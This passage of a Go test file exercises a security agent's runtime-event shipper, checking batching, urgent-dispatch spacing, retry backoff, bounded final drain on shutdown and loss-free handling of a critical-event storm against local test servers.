					t.Fatalf("missing dispatch of %v", want)
				}
			}
		}
		enqueue("1", "2")
		checkBatch()
		enqueue("3")
		checkBatch("1", "2", "3")
		enqueue("4", "5", "6")
		<-time.After(5*time.Second - time.Nanosecond)
		enqueue("7")
		checkBatch()
		<-time.After(time.Nanosecond)
		checkBatch("4", "5", "6", "7")
		<-time.After(7*time.Second - time.Nanosecond)
		checkBatch()
		<-time.After(time.Nanosecond)
		checkBatch("4", "5", "6", "7")
		if sensor.HasHighWater() {
			t.Fatal("successful retry left events queued at high water")
		}
	})
}

func TestRunRuntimeShipperUrgentScheduling(t *testing.T) {
	origSpacing, origTimeout, origFinal, origAttempts, origSleep := runtimeUrgentMinSpacing, runtimeDispatchTimeout, runtimeFinalDrainTimeout, runtimeDispatchMaxAttempts, retrySleepFn
	retrySleepFn = func(ctx context.Context, _ time.Duration) error { return ctx.Err() }
	t.Cleanup(func() {
		runtimeUrgentMinSpacing = origSpacing
		runtimeDispatchTimeout = origTimeout
		runtimeFinalDrainTimeout = origFinal
		runtimeDispatchMaxAttempts = origAttempts
		retrySleepFn = origSleep
	})

	runWithClock := func(name string, fn func(*testing.T)) {
		t.Run(name, func(t *testing.T) { synctest.Test(t, fn) })
	}

	runWithClock("stale urgent signal after regular drain is ignored", func(t *testing.T) {
		var requests atomic.Int32
		client := inMemoryAgentClient(func(w http.ResponseWriter, r *http.Request) {
			requests.Add(1)
			if _, ok := decodeRuntimeBatchForTest(t, r); !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: 1})
		})
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_stale", Severity: models.SeverityCritical, PID: 1, Comm: "crit"})
		if err := shipRuntimeEvents(context.Background(), sensor, client); err != nil {
			t.Fatalf("regular ship error = %v", err)
		}
		if got := requests.Load(); got != 1 {
			t.Fatalf("requests after regular ship = %d, want 1", got)
		}
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan struct{})
		go func() {
			defer close(done)
			runRuntimeShipper(ctx, sensor, client, time.Hour, 0, false)
		}()
		synctest.Wait()
		if got := requests.Load(); got != 1 {
			t.Fatalf("stale urgent signal triggered dispatch: requests = %d, want 1", got)
		}
		cancel()
		select {
		case <-done:
		case <-time.After(time.Second):
			t.Fatal("runRuntimeShipper did not stop")
		}
	})

	t.Run("in-flight critical arrival preserved and shipped", func(t *testing.T) {
		runtimeUrgentMinSpacing = 20 * time.Millisecond
		runtimeDispatchTimeout = 500 * time.Millisecond
		runtimeFinalDrainTimeout = 200 * time.Millisecond
		firstStarted := make(chan struct{})
		release := make(chan struct{})
		var requestNum atomic.Int32
		delivered := make(chan []string, 4)
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			req, ok := decodeRuntimeBatchForTest(t, r)
			if !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			if requestNum.Add(1) == 1 {
				close(firstStarted)
				<-release
			}
			delivered <- runtimeEventIDsForTest(req.Events)
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10, MaxCriticalBuffer: 4})
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan struct{})
		go func() {
			defer close(done)
			runRuntimeShipper(ctx, sensor, client, time.Hour, 0, false)
		}()
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_first", Severity: models.SeverityCritical, PID: 1, Comm: "a"})
		select {
		case <-firstStarted:
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for first urgent dispatch")
		}
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_inflight", Severity: models.SeverityCritical, PID: 2, Comm: "b"})
		if !sensor.HasPendingUrgent() {
			t.Fatal("in-flight critical arrival was not retained as pending urgent")
		}
		close(release)
		var firstIDs, secondIDs []string
		select {
		case firstIDs = <-delivered:
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for first delivery")
		}
		select {
		case secondIDs = <-delivered:
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for in-flight critical delivery")
		}
		if !reflect.DeepEqual(firstIDs, []string{"rte_first"}) {
			t.Fatalf("first delivery = %v, want [rte_first]", firstIDs)
		}
		if !reflect.DeepEqual(secondIDs, []string{"rte_inflight"}) {
			t.Fatalf("second delivery = %v, want [rte_inflight]", secondIDs)
		}
		cancel()
		select {
		case <-done:
		case <-time.After(time.Second):
			t.Fatal("runRuntimeShipper did not stop")
		}
	})

	t.Run("min spacing delays second urgent dispatch", func(t *testing.T) {
		runtimeUrgentMinSpacing = 120 * time.Millisecond
		runtimeDispatchTimeout = 500 * time.Millisecond
		runtimeFinalDrainTimeout = 200 * time.Millisecond
		var mu sync.Mutex
		var times []time.Time
		delivered := make(chan []string, 4)
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			req, ok := decodeRuntimeBatchForTest(t, r)
			if !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			mu.Lock()
			times = append(times, time.Now())
			mu.Unlock()
			delivered <- runtimeEventIDsForTest(req.Events)
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10, MaxCriticalBuffer: 4})
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan struct{})
		go func() {
			defer close(done)
			runRuntimeShipper(ctx, sensor, client, time.Hour, 0, false)
		}()
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_sp1", Severity: models.SeverityCritical, PID: 1, Comm: "a"})
		select {
		case <-delivered:
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for first urgent delivery")
		}
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_sp2", Severity: models.SeverityCritical, PID: 2, Comm: "b"})
		select {
		case ids := <-delivered:
			if !reflect.DeepEqual(ids, []string{"rte_sp2"}) {
				t.Fatalf("second urgent delivery = %v, want [rte_sp2]", ids)
			}
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for second urgent delivery")
		}
		mu.Lock()
		gotTimes := append([]time.Time(nil), times...)
		mu.Unlock()
		if len(gotTimes) != 2 {
			t.Fatalf("delivery times = %d, want 2", len(gotTimes))
		}
		if gap := gotTimes[1].Sub(gotTimes[0]); gap < 90*time.Millisecond {
			t.Fatalf("urgent spacing gap = %s, want >= ~120ms", gap)
		}
		cancel()
		select {
		case <-done:
		case <-time.After(time.Second):
			t.Fatal("runRuntimeShipper did not stop")
		}
	})

	runWithClock("backoff cooldown blocks fresh urgent dispatch until expiry", func(t *testing.T) {
		runtimeUrgentMinSpacing = 10 * time.Millisecond
		runtimeDispatchTimeout = 500 * time.Millisecond
		runtimeFinalDrainTimeout = 100 * time.Millisecond
		runtimeDispatchMaxAttempts = 1
		var requests atomic.Int32
		firstRequest := make(chan struct{})
		client := inMemoryAgentClient(func(w http.ResponseWriter, r *http.Request) {
			n := requests.Add(1)
			if n == 1 {
				close(firstRequest)
			}
			if _, ok := decodeRuntimeBatchForTest(t, r); !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			if n == 1 {
				w.WriteHeader(http.StatusInternalServerError)
				_, _ = w.Write([]byte(`{"error":"boom"}`))
				return
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: 1})
		})
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10, MaxCriticalBuffer: 4})
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan struct{})
		go func() {
			defer close(done)
			runRuntimeShipper(ctx, sensor, client, time.Hour, 0, false)
		}()
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_fail", Severity: models.SeverityCritical, PID: 1, Comm: "a"})
		select {
		case <-firstRequest:
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for first urgent request")
		}
		if requests.Load() != 1 {
			t.Fatalf("requests = %d, want 1", requests.Load())
		}
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_retry", Severity: models.SeverityCritical, PID: 2, Comm: "b"})
		<-time.After(150 * time.Millisecond)
		synctest.Wait()
		if got := requests.Load(); got != 1 {
			t.Fatalf("urgent dispatch bypassed backoff cooldown: requests = %d, want 1", got)
		}
		cancel()
		select {
		case <-done:
		case <-time.After(time.Second):
			t.Fatal("runRuntimeShipper did not stop")
		}
	})

	runWithClock("periodic phase preserved across overlapping urgent dispatch", func(t *testing.T) {
		runtimeUrgentMinSpacing = 10 * time.Millisecond
		runtimeDispatchTimeout = 2 * time.Second
		runtimeFinalDrainTimeout = 200 * time.Millisecond
		firstStarted := make(chan struct{})
		release := make(chan struct{})
		var requestNum atomic.Int32
		periodicAt := make(chan time.Time, 4)
		client := inMemoryAgentClient(func(w http.ResponseWriter, r *http.Request) {
			req, ok := decodeRuntimeBatchForTest(t, r)
			if !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			if requestNum.Add(1) == 1 {
				close(firstStarted)
				<-release
			} else {
				periodicAt <- time.Now()
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		})
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10, MaxCriticalBuffer: 4})
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan struct{})
		start := time.Now()
		go func() {
			defer close(done)
			runRuntimeShipper(ctx, sensor, client, time.Second, 100*time.Millisecond, false)
		}()
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_overlap", Severity: models.SeverityCritical, PID: 1, Comm: "a"})
		select {
		case <-firstStarted:
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for urgent dispatch")
		}
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_periodic_1", PID: 2, Comm: "b"})
		<-time.After(time.Until(start.Add(600 * time.Millisecond)))
		close(release)
		var catchUpAt time.Time
		select {
		case catchUpAt = <-periodicAt:
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for catch-up periodic dispatch")
		}
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_periodic_2", PID: 3, Comm: "c"})
		select {
		case nextAt := <-periodicAt:
			gap := nextAt.Sub(catchUpAt)
			if gap != 500*time.Millisecond {
				t.Fatalf("next periodic gap = %s, want remaining phase (500ms)", gap)
			}
		case <-time.After(1500 * time.Millisecond):
			t.Fatal("timed out waiting for phase-preserving periodic dispatch")
		}
		cancel()
		select {
		case <-done:
		case <-time.After(time.Second):
			t.Fatal("runRuntimeShipper did not stop")
		}
	})
}

func TestRunRuntimeShipperFinalDrainAndStorm(t *testing.T) {
	origSpacing, origTimeout, origFinal, origAttempts, origSleep, origStop := runtimeUrgentMinSpacing, runtimeDispatchTimeout, runtimeFinalDrainTimeout, runtimeDispatchMaxAttempts, retrySleepFn, stopRuntimeSensorFn
	retrySleepFn = func(ctx context.Context, _ time.Duration) error { return ctx.Err() }
	t.Cleanup(func() {
		runtimeUrgentMinSpacing = origSpacing
		runtimeDispatchTimeout = origTimeout
		runtimeFinalDrainTimeout = origFinal
		runtimeDispatchMaxAttempts = origAttempts
		retrySleepFn = origSleep
		stopRuntimeSensorFn = origStop
	})

	t.Run("final drain ships buffered events on shutdown", func(t *testing.T) {
		runtimeFinalDrainTimeout = 500 * time.Millisecond
		delivered := make(chan []string, 1)
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			req, ok := decodeRuntimeBatchForTest(t, r)
			if !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			delivered <- runtimeEventIDsForTest(req.Events)
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_final", PID: 1, Comm: "a"})
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan struct{})
		go func() {
			defer close(done)
			runRuntimeShipper(ctx, sensor, client, time.Hour, 0, false)
		}()
		cancel()
		select {
		case ids := <-delivered:
			if !reflect.DeepEqual(ids, []string{"rte_final"}) {
				t.Fatalf("final drain delivered %v, want [rte_final]", ids)
			}
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for final drain")
		}
		select {
		case <-done:
		case <-time.After(time.Second):
			t.Fatal("runRuntimeShipper did not stop")
		}
		if remaining := sensor.DrainEvents(); len(remaining) != 0 {
			t.Fatalf("remaining after final drain = %d, want 0", len(remaining))
		}
	})

	t.Run("producer shutdown joins before final drain", func(t *testing.T) {
		runtimeFinalDrainTimeout = 500 * time.Millisecond
		var mu sync.Mutex
		var order []string
		delivered := make(chan []string, 1)
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			req, ok := decodeRuntimeBatchForTest(t, r)
			if !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			mu.Lock()
			order = append(order, "post")
			mu.Unlock()
			delivered <- runtimeEventIDsForTest(req.Events)
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
		producerStop := make(chan struct{})
		producerDone := make(chan struct{})
		var stopOnce sync.Once
		closeProducer := func() {
			stopOnce.Do(func() { close(producerStop) })
		}
		defer closeProducer()
		go func() {
			defer close(producerDone)
			<-producerStop
			sensor.Enqueue(models.RuntimeEvent{ID: "rte_producer_last", PID: 2, Comm: "last"})
			mu.Lock()
			order = append(order, "emit")
			mu.Unlock()
		}()
		stopRuntimeSensorFn = func(s *ebpf.Sensor) error {
			closeProducer()
			<-producerDone
			err := s.Stop()
			mu.Lock()
			order = append(order, "stop")
			mu.Unlock()
			return err
		}
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan struct{})
		go func() {
			defer close(done)
			runRuntimeShipper(ctx, sensor, client, time.Hour, 0, false)
		}()
		cancel()
		select {
		case ids := <-delivered:
			if !reflect.DeepEqual(ids, []string{"rte_producer_last"}) {
				t.Fatalf("final drain delivered %v, want [rte_producer_last]", ids)
			}
		case <-time.After(time.Second):
			t.Fatal("timed out waiting for final drain")
		}
		select {
		case <-done:
		case <-time.After(time.Second):
			t.Fatal("runRuntimeShipper did not stop")
		}
		if remaining := sensor.DrainEvents(); len(remaining) != 0 {
			t.Fatalf("remaining after final drain = %d, want 0", len(remaining))
		}
		mu.Lock()
		gotOrder := append([]string(nil), order...)
		mu.Unlock()
		if !reflect.DeepEqual(gotOrder, []string{"emit", "stop", "post"}) {
			t.Fatalf("shutdown ordering = %v, want [emit stop post]", gotOrder)
		}
	})

	t.Run("final drain is bounded by runtimeFinalDrainTimeout and requeues", func(t *testing.T) {
		runtimeFinalDrainTimeout = 60 * time.Millisecond
		runtimeDispatchTimeout = 2 * time.Second
		runtimeDispatchMaxAttempts = 1
		var requests atomic.Int32
		release := make(chan struct{})
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			requests.Add(1)
			<-release
			w.WriteHeader(http.StatusOK)
		}))
		defer srv.Close()
		defer close(release)
		client := NewClient(srv.URL, "secret-token", false)
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 10})
		sensor.Enqueue(models.RuntimeEvent{ID: "rte_bounded", PID: 1, Comm: "a"})
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan struct{})
		go func() {
			defer close(done)
			runRuntimeShipper(ctx, sensor, client, time.Hour, 0, false)
		}()
		start := time.Now()
		cancel()
		select {
		case <-done:
		case <-time.After(time.Second):
			t.Fatal("runRuntimeShipper did not stop within bound")
		}
		if elapsed := time.Since(start); elapsed > 500*time.Millisecond {
			t.Fatalf("shutdown took %s, want bounded near final drain timeout", elapsed)
		}
		if got := requests.Load(); got != 1 {
			t.Fatalf("final drain requests = %d, want 1", got)
		}
		requeued := sensor.DrainEvents()
		if len(requeued) != 1 || requeued[0].ID != "rte_bounded" {
			t.Fatalf("requeued after bounded final drain = %+v, want rte_bounded", requeued)
		}
	})

	t.Run("critical storm ships without deadlock or loss", func(t *testing.T) {
		runtimeUrgentMinSpacing = 5 * time.Millisecond
		runtimeDispatchTimeout = time.Second
		runtimeFinalDrainTimeout = 500 * time.Millisecond
		runtimeDispatchMaxAttempts = 6
		var mu sync.Mutex
		seen := make(map[string]bool)
		var acceptedCount int
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			req, ok := decodeRuntimeBatchForTest(t, r)
			if !ok {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			mu.Lock()
			for _, evt := range req.Events {
				if seen[evt.ID] {
					t.Errorf("duplicate delivered event ID %q", evt.ID)
				}
				seen[evt.ID] = true
				acceptedCount++
			}
			mu.Unlock()
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(RuntimeResponse{Accepted: len(req.Events)})
		}))
		defer srv.Close()
		client := NewClient(srv.URL, "secret-token", false)
		var inFlight atomic.Int32
		baseRT := client.HTTP.Transport
		if baseRT == nil {
			baseRT = http.DefaultTransport
		}
		client.HTTP.Transport = roundTripperFunc(func(req *http.Request) (*http.Response, error) {
			inFlight.Add(1)
			resp, err := baseRT.RoundTrip(req)
			if err != nil || resp == nil || resp.Body == nil {
				inFlight.Add(-1)
				return resp, err
			}
			var once sync.Once
			origBody := resp.Body
			resp.Body = struct {
				io.Reader
				io.Closer
			}{
				Reader: origBody,
				Closer: closeFunc(func() error {
					err := origBody.Close()
					once.Do(func() { inFlight.Add(-1) })
					return err
				}),
			}
			return resp, nil
		})
		sensor := ebpf.NewSensor(ebpf.SensorOptions{MaxBuffer: 4, MaxCriticalBuffer: 8})
		ctx, cancel := context.WithCancel(context.Background())
		done := make(chan struct{})
		go func() {
			defer close(done)
			runRuntimeShipper(ctx, sensor, client, time.Hour, 0, false)
		}()
		const total = 120
		for i := 0; i < total; i++ {
			sensor.Enqueue(models.RuntimeEvent{
				ID:       "rte_storm_" + strconv.Itoa(i),
				Severity: models.SeverityCritical,
				PID:      uint32(i + 1),
				Comm:     "crit",
			})
		}
		deadline := time.Now().Add(3 * time.Second)
		pollTicker := time.NewTicker(10 * time.Millisecond)
		defer pollTicker.Stop()
		for {
			mu.Lock()
			delivered := acceptedCount
			mu.Unlock()
			dropped := sensor.Status().EventsDropped
			if (int64(delivered)+dropped >= total && inFlight.Load() == 0 && !sensor.HasPendingUrgent()) || time.Now().After(deadline) {
				break
			}
			<-pollTicker.C
		}
		cancel()
		select {
		case <-done:
		case <-time.After(2 * time.Second):
			t.Fatal("runRuntimeShipper did not stop after storm")
		}
		mu.Lock()
		delivered := acceptedCount
		deliveredIDs := make([]string, 0, len(seen))
		for eventID := range seen {
			deliveredIDs = append(deliveredIDs, eventID)
		}
		mu.Unlock()
		dropped := sensor.Status().EventsDropped
		if int64(delivered)+dropped != total {
			t.Fatalf("delivered=%d dropped=%d, want total %d", delivered, dropped, total)
		}
		if len(deliveredIDs) != delivered {
			t.Fatalf("unique delivered IDs = %d, want %d", len(deliveredIDs), delivered)
		}
		for _, eventID := range deliveredIDs {
			if !strings.HasPrefix(eventID, "rte_storm_") {
				t.Fatalf("unexpected delivered ID %q", eventID)
			}
		}
	})
}
